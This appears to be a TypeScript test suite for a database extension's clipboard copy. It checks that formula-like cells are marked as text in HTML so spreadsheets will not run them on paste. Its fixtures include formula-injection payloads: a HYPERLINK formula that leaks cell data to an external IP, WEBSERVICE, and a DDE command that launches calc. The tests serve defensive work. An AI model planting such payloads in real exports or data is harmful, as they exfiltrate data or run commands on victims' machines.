import './vscode_mock_setup';

import { afterEach, it } from 'node:test';
import assert from 'node:assert';
import { createCsvTextInspection, inspectCsvTextChunk } from '../../src/core/export-encoding';

const stateModulePath = '../../core/ui/modules/state.js';
const clipboardModulePath = '../../core/ui/modules/clipboard.js';

let navigatorDescriptor: PropertyDescriptor | undefined;
let itemDescriptor: PropertyDescriptor | undefined;

afterEach(async () => {
    if (navigatorDescriptor) {
        Object.defineProperty(globalThis, 'navigator', navigatorDescriptor);
    } else {
        delete (globalThis as any).navigator;
    }
    navigatorDescriptor = undefined;
    if (itemDescriptor) {
        Object.defineProperty(globalThis, 'ClipboardItem', itemDescriptor);
    } else {
        delete (globalThis as any).ClipboardItem;
    }
    itemDescriptor = undefined;
    delete (globalThis as any).document;

    const { state } = await import(stateModulePath);
    state.selectedTableType = null;
    state.tableColumns = [];
    state.gridData = [];
    state.gridExactIntegerTexts = {};
    state.gridOversizedCells = {};
    state.selectedCells = [];
    state.selectedRowIds.clear();
    state.pinnedColumns.clear();
    state.pinnedRowIds.clear();
});

/**
 * A document whose copy command fires a copy event at the listeners the copy
 * registered, as WebKit and Chromium do, and records what they set; with
 * `fires: false` the command runs and no event comes.
 */
async function captureClipboard({ fires = true, items = true, refuseItems = false } = {}) {
    const writes: string[] = [];
    const itemWrites: Array<Record<string, string>> = [];
    const flavors: Array<Record<string, string>> = [];
    const listeners = new Map<string, Set<(event: any) => void>>();
    let commands = 0;
    navigatorDescriptor = Object.getOwnPropertyDescriptor(globalThis, 'navigator');
    Object.defineProperty(globalThis, 'navigator', {
        configurable: true,
        value: {
            clipboard: {
                writeText: async (text: string) => { writes.push(text); },
                ...(items ? {
                    write: async (list: any[]) => {
                        if (refuseItems) throw new Error('NotAllowedError');
                        assert.strictEqual(list.length, 1);
                        const entry: Record<string, string> = {};
                        for (const [type, blob] of Object.entries(list[0].parts as Record<string, Blob>)) {
                            assert.strictEqual(blob.type, type);
                            entry[type] = await blob.text();
                        }
                        itemWrites.push(entry);
                    }
                } : {})
            }
        }
    });
    itemDescriptor = Object.getOwnPropertyDescriptor(globalThis, 'ClipboardItem');
    Object.defineProperty(globalThis, 'ClipboardItem', {
        configurable: true,
        writable: true,
        value: items ? class { constructor(public parts: Record<string, Blob>) {} } : undefined
    });
    (globalThis as any).document = {
        getElementById() { return null; },
        addEventListener(type: string, listener: (event: any) => void) {
            if (!listeners.has(type)) listeners.set(type, new Set());
            listeners.get(type)!.add(listener);
        },
        removeEventListener(type: string, listener: (event: any) => void) {
            listeners.get(type)?.delete(listener);
        },
        execCommand(command: string) {
            assert.strictEqual(command, 'copy');
            commands++;
            if (!fires) return false;
            const data: Record<string, string> = {};
            const event = {
                clipboardData: { setData(type: string, value: string) { data[type] = value; } },
                preventDefault() {},
                stopImmediatePropagation() {}
            };
            for (const listener of listeners.get('copy') ?? []) listener(event);
            flavors.push(data);
            return true;
        }
    };
    const { state } = await import(stateModulePath);
    const { copyCellsToClipboard, copySelectedRowsToClipboard } = await import(clipboardModulePath);
    return {
        writes,
        itemWrites,
        flavors,
        commands: () => commands,
        listenerCount: () => [...listeners.values()].reduce((sum, set) => sum + set.size, 0),
        state,
        copyCellsToClipboard,
        copySelectedRowsToClipboard
    };
}

const TEXT = '<td style="mso-number-format:\'\\@\'" sdnum="1033;0;@">';

function loadGrid(state: any, columns: string[], rows: unknown[][]) {
    state.selectedTableType = 'table';
    state.tableColumns = columns.map(name => ({ name, type: '' }));
    state.gridData = rows.map(row => [...row]);
}

function selectAllCells(state: any) {
    state.selectedCells = state.gridData.flatMap((row: any[], rowIdx: number) => (
        state.tableColumns.map((_column: any, colIdx: number) => ({
            rowIdx,
            colIdx,
            rowId: row[0],
            value: row[colIdx + 1]
        }))
    ));
}

// Database text a spreadsheet would run as a formula, or that would spill
// into another cell, beside numbers and ordinary text.
const HOSTILE: unknown[][] = [
    [1, '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")', -5],
    [2, '=WEBSERVICE (A1)', 1.5],
    [3, "=cmd|' /C calc'!A0", 0],
    [4, ' \u200B@SUM(A1)', null],
    [5, '\uFF1D1', '-12.50'],
    [6, 'a\tb\nc  d', new Uint8Array([1, 2])],
    [7, 'x<y & "z"', 'plain']
];

it('keeps an ordinary copy exactly as before: the text alone, written as text', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['name', 'amount'], [
        [1, 'Alice', -5],
        [2, '-12.50', 1.5],
        [3, '2024-01-01', '00123'],
        [4, 'two  spaces', null]
    ]);
    selectAllCells(clipboard.state);
    await clipboard.copyCellsToClipboard();
    assert.deepStrictEqual(clipboard.writes, ['Alice\t-5\n-12.50\t1.5\n2024-01-01\t00123\ntwo  spaces\t']);
    assert.strictEqual(clipboard.commands(), 0);

    clipboard.writes.length = 0;
    clipboard.state.selectedCells = [];
    clipboard.state.selectedRowIds = new Set([1, 2, 3, 4]);
    await clipboard.copySelectedRowsToClipboard();
    assert.deepStrictEqual(clipboard.writes, ['name\tamount\nAlice\t-5\n-12.50\t1.5\n2024-01-01\t00123\ntwo  spaces\t']);
    assert.strictEqual(clipboard.commands(), 0);
});

it('adds the cells as HTML text cells to a multi-cell copy, its text unchanged', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['note', 'n'], HOSTILE);
    selectAllCells(clipboard.state);

    await clipboard.copyCellsToClipboard();

    assert.deepStrictEqual(clipboard.writes, []);
    assert.strictEqual(clipboard.flavors.length, 1);
    // The text the copy wrote at 4d9d880: tabs and LFs in a value turned into spaces.
    assert.strictEqual(clipboard.flavors[0]['text/plain'], [
        '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")\t-5',
        '=WEBSERVICE (A1)\t1.5',
        "=cmd|' /C calc'!A0\t0",
        ' \u200B@SUM(A1)\t',
        '\uFF1D1\t-12.50',
        'a b c  d\t[BLOB]',
        'x<y & "z"\tplain'
    ].join('\n'));
    assert.strictEqual(clipboard.flavors[0]['text/html'], '<meta charset="utf-8"><table>' + [
        `<tr>${TEXT}=HYPERLINK(&quot;http://203.0.113.9/?d=&quot;&amp;A2,&quot;x&quot;)</td><td>-5</td></tr>`,
        `<tr>${TEXT}=WEBSERVICE (A1)</td><td>1.5</td></tr>`,
        `<tr>${TEXT}=cmd|' /C calc'!A0</td><td>0</td></tr>`,
        `<tr>${TEXT}&nbsp;\u200B@SUM(A1)</td><td></td></tr>`,
        `<tr>${TEXT}\uFF1D1</td><td>-12.50</td></tr>`,
        '<tr><td>a b c&nbsp;&nbsp;d</td><td>[BLOB]</td></tr>',
        '<tr><td>x&lt;y &amp; &quot;z&quot;</td><td>plain</td></tr>'
    ].join('') + '</table>');
    assert.strictEqual(clipboard.listenerCount(), 0);
});

it('adds the cells as HTML to a row copy, each value and column name in its own cell', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['a\tb', '+n'], HOSTILE);
    clipboard.state.selectedRowIds = new Set(HOSTILE.map(row => row[0]));

    await clipboard.copySelectedRowsToClipboard();

    assert.deepStrictEqual(clipboard.writes, []);
    // The text the copy wrote at 4d9d880: values and names as they are.
    assert.strictEqual(clipboard.flavors[0]['text/plain'], [
        'a\tb\t+n',
        '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")\t-5',
        '=WEBSERVICE (A1)\t1.5',
        "=cmd|' /C calc'!A0\t0",
        ' \u200B@SUM(A1)\t',
        '\uFF1D1\t-12.50',
        'a\tb\nc  d\t[BLOB]',
        'x<y & "z"\tplain'
    ].join('\n'));
    const html = clipboard.flavors[0]['text/html'];
    assert.ok(html.startsWith(`<meta charset="utf-8"><table><tr>${TEXT}a&#9;b</td>${TEXT}+n</td></tr>`), html);
    assert.ok(html.includes(
        `<tr>${TEXT}a&#9;b<br style="mso-data-placement:same-cell">c&nbsp;&nbsp;d</td><td>[BLOB]</td></tr>`
    ), html);
    assert.strictEqual((html.match(/<tr>/g) ?? []).length, HOSTILE.length + 1);
});

it('writes both flavors as one ClipboardItem when no copy event comes', async () => {
    const clipboard = await captureClipboard({ fires: false });
    loadGrid(clipboard.state, ['note', 'n'], HOSTILE.slice(0, 2));
    selectAllCells(clipboard.state);

    await clipboard.copyCellsToClipboard();

    assert.strictEqual(clipboard.commands(), 1);
    assert.deepStrictEqual(clipboard.writes, []);
    assert.deepStrictEqual(clipboard.itemWrites, [{
        'text/plain': '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")\t-5\n=WEBSERVICE (A1)\t1.5',
        'text/html': '<meta charset="utf-8"><table>' +
            `<tr>${TEXT}=HYPERLINK(&quot;http://203.0.113.9/?d=&quot;&amp;A2,&quot;x&quot;)</td><td>-5</td></tr>` +
            `<tr>${TEXT}=WEBSERVICE (A1)</td><td>1.5</td></tr></table>`
    }]);
    assert.strictEqual(clipboard.listenerCount(), 0);
});

for (const [name, options] of [
    ['missing', { fires: false, items: false }],
    ['refused', { fires: false, refuseItems: true }]
] as const) {
    it(`writes the text alone, and says the paste is unguarded, when ClipboardItem is ${name}`, async () => {
        const clipboard = await captureClipboard(options);
        loadGrid(clipboard.state, ['note', 'n'], HOSTILE.slice(0, 2));
        selectAllCells(clipboard.state);
        const warn = console.warn;
        const warnings: unknown[][] = [];
        console.warn = (...args: unknown[]) => { warnings.push(args); };
        try {
            await clipboard.copyCellsToClipboard();
        } finally {
            console.warn = warn;
        }
        assert.deepStrictEqual(clipboard.itemWrites, []);
        assert.deepStrictEqual(clipboard.writes, [
            '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")\t-5\n=WEBSERVICE (A1)\t1.5'
        ]);
        assert.ok(warnings.some(args => /not guarded.*F8/.test(String(args[0]))), JSON.stringify(warnings));
    });
}

it('keeps a single-cell copy as the value itself, with an HTML text cell for a formula', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['note', 'n'], HOSTILE);
    clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: HOSTILE[0][1] }];

    await clipboard.copyCellsToClipboard();

    assert.deepStrictEqual(clipboard.writes, []);
    assert.deepStrictEqual(clipboard.flavors, [{
        'text/plain': HOSTILE[0][1],
        'text/html': `<meta charset="utf-8"><table><tr>${TEXT}=HYPERLINK(&quot;http://203.0.113.9/?d=&quot;&amp;A2,&quot;x&quot;)</td></tr></table>`
    }]);

    // An ordinary value is copied as before: the text alone.
    clipboard.state.selectedCells = [{ rowIdx: 6, colIdx: 0, rowId: 7, value: HOSTILE[6][1] }];
    await clipboard.copyCellsToClipboard();
    clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 1, rowId: 1, value: HOSTILE[0][2] }];
    await clipboard.copyCellsToClipboard();
    assert.deepStrictEqual(clipboard.writes, ['x<y & "z"', '-5']);
    assert.strictEqual(clipboard.commands(), 1);
});

// The rule a copy's cells are judged by, cell by cell: a cell needs the text
// mark when it is not a plain number and holds a tab or a line break, or
// starts with what the CSV export treats as a formula.
function cellNeedsMark(text: string): boolean {
    if (/^[+-]?(?:\d+(?:[.,]\d+)*|[.,]\d+)(?:[eE][+-]?\d+)?$/.test(text)) return false;
    if (/[\t\r\n]/.test(text)) return true;
    const inspection = createCsvTextInspection();
    inspectCsvTextChunk(inspection, text);
    return inspection.dangerousPrefix;
}

// Formula characters (full-width too), a sign, digits and number punctuation,
// a letter, spaces (NBSP), format characters (a BMP one and an astral one), a
// lone surrogate, and the separators themselves.
const SYMBOLS = ['=', '\uFF1D', '-', '+', '@', '5', '.', ',', 'e', 'a', ' ', '\u00A0', '\u200B', '\u{E0001}', '\uD800', '\t', '\n', '\r'];
const SHORT_VALUES = ['', ...SYMBOLS, ...SYMBOLS.flatMap(a => SYMBOLS.map(b => a + b))];
const NUMBERS = ['-12.50', '+1e5', '-.5', '1,234.5', '-1,234.5e-3', '-5x', '- 5', '5-', '--5', '1e', '+'];

function seeded(seed: number) {
    let s = seed >>> 0;
    return () => { s = (Math.imul(s, 1664525) + 1013904223) >>> 0; return s / 2 ** 32; };
}

it('adds HTML to exactly the copies whose cells, judged one by one, need the text mark', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const outcome = () => {
        const html = clipboard.flavors.length > 0;
        assert.strictEqual(clipboard.writes.length + clipboard.flavors.length, 1);
        clipboard.writes.length = 0;
        clipboard.flavors.length = 0;
        return html;
    };
    const three = SYMBOLS.flatMap(a => SYMBOLS.flatMap(b => SYMBOLS.map(c => a + b + c)));
    // One cell: every value of up to three symbols, and the number shapes.
    loadGrid(state, ['v'], [[1, '']]);
    for (const value of [...SHORT_VALUES, ...three, ...NUMBERS]) {
        state.gridData[0][1] = value;
        state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value }];
        await clipboard.copyCellsToClipboard();
        assert.strictEqual(outcome(), cellNeedsMark(value), JSON.stringify(value));
    }
    const random = seeded(20261205);
    const pick = () => {
        const r = random();
        const pool = r < 0.6 ? SHORT_VALUES : r < 0.8 ? NUMBERS : three;
        return pool[Math.floor(random() * pool.length)];
    };
    for (let round = 0; round < 4000; round++) {
        const columns = [round % 3 === 0 ? pick() : 'a', 'b'];
        const rows = [[1, pick(), pick()], [2, pick(), pick()]];
        loadGrid(state, columns, rows);
        // Several cells: a tab or LF in a value became a space in the text.
        selectAllCells(state);
        await clipboard.copyCellsToClipboard();
        const cells = rows.flatMap(row => row.slice(1).map(value => String(value).replace(/\t/g, ' ').replace(/\n/g, ' ')));
        assert.strictEqual(outcome(), cells.some(cellNeedsMark), JSON.stringify(rows));
        // Rows: the values and the column names as they are.
        state.selectedCells = [];
        state.selectedRowIds = new Set([1, 2]);
        await clipboard.copySelectedRowsToClipboard();
        const named = [...columns, ...rows.flatMap(row => row.slice(1).map(String))];
        assert.strictEqual(outcome(), named.some(cellNeedsMark), JSON.stringify({ columns, rows }));
    }
});

it('reads no cell one by one for a copy that needs no HTML', async () => {
    // Judging every cell ran its tests on each (PLAIN_NUMBER, CELL_BREAK, the
    // CSV prefix): the regular-expression tests a copy runs now do not grow
    // with its cells. A deterministic count, not a timing.
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const tests = async (rowCount: number) => {
        loadGrid(state, ['name', 'city', 'amount'], Array.from({ length: rowCount }, (_, i) => [i + 1, 'customer ' + i, 'Via Roma ' + i + ', Milano', i * 7.25]));
        state.selectedCells = [];
        state.selectedRowIds = new Set(state.gridData.map((row: unknown[]) => row[0]));
        const test = RegExp.prototype.test;
        let count = 0;
        RegExp.prototype.test = function (this: RegExp, value: string) { count++; return test.call(this, value); };
        try {
            await clipboard.copySelectedRowsToClipboard();
            selectAllCells(state);
            await clipboard.copyCellsToClipboard();
        } finally {
            RegExp.prototype.test = test;
        }
        assert.strictEqual(clipboard.flavors.length, 0);
        assert.strictEqual(clipboard.writes.length, 2);
        clipboard.writes.length = 0;
        return count;
    };
    // Warmed first: a cell's first character is judged once, the first time
    // a copy meets it.
    await tests(2000);
    const few = await tests(10);
    const many = await tests(2000);
    assert.strictEqual(many, few);
});
